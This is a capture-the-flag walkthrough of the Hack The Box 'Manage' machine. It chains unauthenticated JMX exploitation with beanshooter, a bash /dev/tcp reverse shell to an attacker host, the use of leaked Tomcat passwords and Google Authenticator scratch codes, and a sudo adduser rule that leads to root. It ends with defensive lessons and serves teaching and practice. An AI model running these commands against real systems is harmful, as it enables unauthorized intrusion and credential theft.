# Hack The Box — Manage
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Manage  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial Access:** Unauthenticated Java RMI / JMX  
**Privilege Escalation:** Backup Credential Exposure and Sudo Misconfiguration

---

## 1. Overview
![](images/2.png)
Manage is a Linux machine that exposes a Java RMI registry alongside an Apache Tomcat web server. The RMI service provides access to a JMX management interface without requiring authentication.

By interacting with the exposed JMX endpoint, it is possible to enumerate registered MBeans and retrieve sensitive information from Tomcat's user database. The unauthenticated management interface also provides a route to remote command execution through malicious MBean deployment.

After obtaining a shell as the `tomcat` user, I discovered a backup archive belonging to `useradmin`. The archive contained SSH-related files and Google Authenticator configuration data, including the user's TOTP secret and recovery codes.

The recovered information allowed access to the `useradmin` account. Finally, a permissive sudo rule involving `adduser` provided a way to create another local account and obtain unrestricted sudo access.

**Attack Chain:**

```text
Unauthenticated Java RMI / JMX
          |
          v
MBean Enumeration and Deployment
          |
          v
Remote Command Execution as tomcat
          |
          v
Read useradmin Backup Archive
          |
          v
Recover Password and 2FA Information
          |
          v
Access useradmin Account
          |
          v
Abuse Sudo adduser Permission
          |
          v
Create Privileged Account
          |
          v
Root Access
```

---

## 2. Reconnaissance

### 2.1 Initial Port Scan

I began by running a comprehensive Nmap scan to identify the services exposed by the target.

```bash
iamwhoiam@stp369:~/HTB/Manage$ nmap -A -Pn <TARGET_IP> -oA nmap
```

**Discovered services:**

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.9p1 (Ubuntu) |
| 2222/tcp | Java RMI | RMI Registry |
| 8080/tcp | HTTP | Apache Tomcat 10.1.19 |

Two services immediately deserved closer inspection:

- **2222/tcp:** A Java RMI registry, which appeared to expose a remote JMX management endpoint.
- **8080/tcp:** An Apache Tomcat web server running version 10.1.19.

The RMI service was particularly interesting because an exposed management interface can provide access to sensitive application information and administrative functionality.

### 2.2 Web Application Enumeration

I added the target hostname to my local hosts file:

```bash
iamwhoiam@stp369:~/HTB/Manage$ echo "<TARGET_IP> manage.htb" | sudo tee -a /etc/hosts
```

I then opened the application:

```text
http://manage.htb:8080
```

The page displayed the default Apache Tomcat landing page, confirming the server version.

I also checked the Tomcat Manager application:

```text
http://manage.htb:8080/manager/html
```

The request returned:

```text
403 Access Denied
```

The Manager application was not accessible remotely. Tomcat commonly restricts this interface through its `RemoteAddrValve` configuration and also requires appropriate Manager credentials.

Rather than spending time trying to access the restricted web interface, I shifted my attention to the exposed RMI service.

---

## 3. Java RMI Enumeration

### 3.1 Using remote-method-guesser

I used [remote-method-guesser](https://github.com/qtc-de/remote-method-guesser) to inspect the RMI registry and identify potentially interesting remote objects.

```bash
iamwhoiam@stp369:~/HTB/Manage$ java -jar rmg-5.1.0-jar-with-dependencies.jar enum <TARGET_IP> 2222
```

The tool returned the following important information:

```text
[+] RMI registry bound names:
[+]     - jmxrmi
[+]             --> javax.management.remote.rmi.RMIServerImpl_Stub
[+]                 Endpoint: 127.0.1.1:36571
[+]
[+] RMI server Security Manager enumeration:
[+]     - Caught Exception containing 'no security manager'
[+]       --> The server does not use a Security Manager.
[+]
[+] RMI server JEP290 enumeration:
[+]     - DGC rejected deserialization of java.util.HashMap
[+]       Vulnerability Status: Non Vulnerable
[+]
[+] RMI registry localhost bypass enumeration (CVE-2019-2684):
[+]     - Registry rejected unbind call cause it was not sent from localhost.
[+]       Vulnerability Status: Non Vulnerable
```

**Important observations:**

1. The registry contained a binding named `jmxrmi`.
2. The remote object was an `RMIServerImpl_Stub`, confirming that the service exposed JMX functionality.
3. No Java Security Manager was configured.
4. JEP290 deserialization filtering was detected at the Distributed Garbage Collection layer.
5. The tested CVE-2019-2684 localhost bypass did not work.

The classic RMI registry attacks were therefore not the most promising route. I decided to investigate the JMX management interface directly.

---

## 4. JMX Enumeration with Beanshooter

### 4.1 Enumerating MBeans

[Beanshooter](https://github.com/qtc-de/beanshooter) is designed specifically for interacting with and testing exposed Java JMX services.

I used its enumeration functionality:

```bash
iamwhoiam@stp369:~/HTB/Manage$ java -jar beanshooter-4.1.0-jar-with-dependencies.jar enum <TARGET_IP> 2222
```

The most important part of the output was:

```text
[+] Checking for unauthorized access:
[+]     - Remote MBean server does not require authentication.
[+]       Vulnerability Status: Vulnerable
[+]
[+] Checking pre-auth deserialization behavior:
[+]     - Remote MBeanServer rejected the payload class.
[+]       Vulnerability Status: Non Vulnerable
[+]
[+] Checking available MBeans:
[+]     - 167 MBeans are currently registered on the MBean server.
[+]       Listing 145 non default MBeans:
```

The output also identified several interesting MBeans:

```text
org.apache.tomcat.util.modeler.BaseModelMBean
jdk.management.jfr.FlightRecorderMXBeanImpl
com.sun.management.internal.HotSpotDiagnostic
com.sun.management.internal.DiagnosticCommandImpl
org.apache.catalina.mbeans.MemoryUserDatabaseMBean
```

The most important finding was:

```text
Remote MBean server does not require authentication.
```

Anyone able to connect to the exposed service could interact with the MBean server without supplying credentials.

### 4.2 Extracting Tomcat Credentials

Beanshooter also identified the Tomcat user database through the `MemoryUserDatabaseMBean`.

It recovered two application accounts:

```text
Username: manager
Password: fhErvo2r9wuTEYiYgt
Roles: manage-gui

Username: admin
Password: onyRPCkaG4iX72BrRtKgbszd
Roles: role1
```

These credentials were useful because they exposed information that should not have been available through an unauthenticated remote management interface.

Although the Tomcat Manager web application was restricted, I kept the recovered passwords for further testing.

---

## 5. Initial Access — Unauthenticated JMX to RCE

### 5.1 Deploying a Malicious MBean

Since the JMX service accepted unauthenticated connections, I investigated whether I could deploy a custom MBean.

Beanshooter provides a `standard` module that uses a `TemplatesImpl`-based payload to trigger Java code execution through the MBean registration and invocation process.

I executed:

```bash
iamwhoiam@stp369:~/HTB/Manage$ java -jar beanshooter-4.1.0-jar-with-dependencies.jar standard <TARGET_IP> 2222 tonka
```

The tool reported:

```text
[+] Creating a TemplateImpl payload object to abuse StandardMBean
[+] Deploying MBean: StandardMBean
[+] MBean with object name de.qtc.beanshooter:standard=... was successfully deployed.
[+] Caught NullPointerException while invoking the newTransformer action.
[+] This is expected behavior and the attack most likely worked :)
[+] Removing MBean ... MBean was successfully removed.
```

The `NullPointerException` was reported as expected by the tool during this exploitation process. It did not necessarily indicate that the payload had failed.

### 5.2 Opening the Tonka Shell

After deploying the payload, I used Beanshooter's Tonka functionality to interact with the target:

```bash
iamwhoiam@stp369:~/HTB/Manage$ java -jar beanshooter-4.1.0-jar-with-dependencies.jar tonka shell <TARGET_IP> 2222
```

The remote command interface was available.

I checked the current account:

```bash
tomcat@manage:/$ id
```

**Output:**

```text
uid=1001(tomcat) gid=1001(tomcat) groups=1001(tomcat)
```

This confirmed remote command execution as the `tomcat` service account.

### 5.3 Establishing a Reverse Shell

For a more convenient interactive session, I used a reverse shell.

First, I started a listener on the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Manage$ nc -lvnp 4444
```

Then, from the remote command interface, I executed:

```bash
bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'
```

The connection returned to my listener, providing a shell as `tomcat`.

### 5.4 Locating the User Flag

I searched the filesystem for the user flag:

```bash
tomcat@manage:/home$ find / -type f -name 'user.txt' 2>/dev/null
```

The file was located at:

```text
/opt/tomcat/user.txt
```

I read it using:

```bash
tomcat@manage:/home$ cat /opt/tomcat/user.txt
```

The user flag was successfully retrieved.

---

## 6. Privilege Escalation — tomcat to useradmin

### 6.1 Inspecting Home Directories

After obtaining the `tomcat` shell, I enumerated the home directories:

```bash
tomcat@manage:/home$ ls
```

**Output:**

```text
karl
useradmin
```

The `useradmin` directory looked interesting, so I inspected its backup folder:

```bash
tomcat@manage:/home$ ls useradmin/backups/
```

It contained:

```text
backup.tar.gz
```

The archive was readable by the `tomcat` account, making it worth investigating.

### 6.2 Understanding the Extraction Permission Issue

My first attempt was to extract the archive directly from its original location:

```bash
tomcat@manage:/home$ tar -xvf useradmin/backups/backup.tar.gz
```

However, the extraction failed with permission errors:

```text
./.ssh/id_ed25519
tar: ./.ssh: Cannot mkdir: Permission denied
```

Although the archive could be read, extracting its contents in the original location was restricted by filesystem permissions.

The solution was to copy the archive into a directory writable by `tomcat` and extract it there.

### 6.3 Copying and Extracting the Archive

I created a temporary directory:

```bash
tomcat@manage:/home$ mkdir -p /tmp/backup
```

Then copied the archive:

```bash
tomcat@manage:/home$ cp /home/useradmin/backups/backup.tar.gz /tmp/backup/
```

I moved into the temporary directory:

```bash
tomcat@manage:/home$ cd /tmp/backup
```

Finally, I extracted the archive:

```bash
tomcat@manage:/tmp/backup$ tar -xvf backup.tar.gz
```

The extraction succeeded and revealed several files:

```text
./.ssh/id_ed25519
./.ssh/authorized_keys
./.ssh/id_ed25519.pub
./.bashrc
./.google_authenticator
./.cache/motd.legal-displayed
./.bash_history
```

Two particularly interesting files were:

- `.ssh/id_ed25519` — the user's SSH private key.
- `.google_authenticator` — the Google Authenticator configuration.

### 6.4 Recovering Google Authenticator Information

I inspected the authentication configuration:

```bash
tomcat@manage:/tmp/backup$ cat .google_authenticator
```

The file contained a TOTP secret and multiple recovery codes.

A simplified representation of the contents was:

```text
CLSSSMHYGLENX5HAIFBQ6L35UM

" RATE_LIMIT 3 30 ...
" WINDOW_SIZE 3
" DISALLOW_REUSE ...
" TOTP_AUTH

99852083
20312647
73235136
...
```

This was a major discovery.

The file contained the information required by the Google Authenticator PAM configuration:

- A secret used to generate time-based one-time passwords.
- One-time scratch codes that could be used as recovery codes.

These codes could satisfy the second authentication factor when logging in as `useradmin`.

### 6.5 Recovering the Linux Account Password

Earlier, Beanshooter had exposed the Tomcat `admin` account password:

```text
onyRPCkaG4iX72BrRtKgbszd
```

I tested this credential against the Linux `useradmin` account.

The password was reused.

With the password and one of the recovered scratch codes, I could authenticate as `useradmin`.

### 6.6 Switching to useradmin

I used `su` to switch accounts:

```bash
tomcat@manage:/tmp/backup$ su useradmin
```

I entered the recovered password:

```text
Password: onyRPCkaG4iX72BrRtKgbszd
```

When prompted for the second factor, I supplied one of the recovered scratch codes:

```text
Verification code: 99852083
```

The authentication succeeded:

```text
useradmin@manage:/tmp/backup$ id
uid=1002(useradmin) gid=1002(useradmin) groups=1002(useradmin)
```

I now had access to the `useradmin` account.

---

## 7. Privilege Escalation — useradmin to root

### 7.1 Checking Sudo Permissions

The next step was to enumerate the sudo permissions assigned to `useradmin`.

```bash
useradmin@manage:/home$ sudo -l
```

**Output:**

```text
User useradmin may run the following commands on manage:

    (ALL : ALL) NOPASSWD: /usr/sbin/adduser ^[a-zA-Z0-9]+$
```

This rule allowed `useradmin` to execute `/usr/sbin/adduser` as any user, without a password prompt.

The regular expression restricted the supplied username to alphanumeric characters, but it did not restrict which valid username could be created.

This was potentially dangerous because the `adduser` command itself runs with root privileges through sudo.

### 7.2 Creating a New Local Account

I used the permitted command to create a new account named `admin`:

```bash
useradmin@manage:/home$ sudo adduser admin
```

The system began creating the new user:

```text
Adding user `admin' ...
Adding new group `admin' (1003) ...
Adding new user `admin' (1003) with group `admin' ...
New password:
Retype new password:
...
```

I supplied a password of my choice and completed the account creation process.

### 7.3 Checking the New Account's Permissions

I switched to the newly created account:

```bash
useradmin@manage:/home$ su admin
```

After entering the password, I checked its sudo permissions:

```bash
admin@manage:/home$ sudo -l
```

**Output:**

```text
User admin may run the following commands on manage:

    (ALL) ALL
```

The new account had unrestricted sudo privileges.

This behavior resulted from the machine's account/group or sudoers configuration, which granted the newly created account full sudo access.

### 7.4 Obtaining Root Access

With unrestricted sudo permission, I launched a root shell:

```bash
admin@manage:/home$ sudo su
```

I verified the current identity:

```bash
root@manage:~# whoami
```

**Output:**

```text
root
```

Finally, I read the root flag:

```bash
root@manage:~# cat /root/root.txt
```

Root access was successfully obtained, completing the machine.

---

## 8. Final Attack Path

```text
Nmap Enumeration
       |
       v
Identify Java RMI on Port 2222
       |
       v
Discover Unauthenticated JMX
       |
       v
Enumerate MBeans with Beanshooter
       |
       v
Extract Tomcat Credentials
       |
       v
Deploy Malicious MBean
       |
       v
RCE as tomcat
       |
       v
Locate useradmin Backup Archive
       |
       v
Extract SSH and Google Authenticator Files
       |
       v
Recover Password and Scratch Codes
       |
       v
Authenticate as useradmin
       |
       v
Abuse Sudo adduser Rule
       |
       v
Create admin Account
       |
       v
Unrestricted Sudo Access
       |
       v
Root
```
![](images/3.png)

---

## 9. Security Lessons

The Manage machine demonstrates how several seemingly separate configuration weaknesses can combine into a complete system compromise.

**Important lessons:**

1. **Secure Java RMI and JMX:** Remote management interfaces should never be exposed without authentication and appropriate network restrictions.
2. **Restrict MBean access:** An unauthenticated MBean server can expose sensitive application information and administrative functionality.
3. **Protect application credentials:** Passwords stored in Tomcat's user database should not be retrievable through unrestricted remote management interfaces.
4. **Secure backup archives:** Backups may contain private SSH keys, authentication secrets, recovery codes, and other sensitive information.
5. **Protect multi-factor authentication data:** Google Authenticator secrets and scratch codes must be protected with the same care as passwords.
6. **Avoid credential reuse:** Application credentials should not be reused for Linux accounts.
7. **Review sudo rules carefully:** Permitting account-management commands through sudo can introduce serious privilege-escalation paths.
8. **Audit account and group policies:** Newly created accounts should not inherit unrestricted administrative permissions unintentionally.

**Disclaimer:** This write-up is for educational purposes and documents testing within the authorized Hack The Box environment. Do not attempt these techniques against systems without explicit permission.
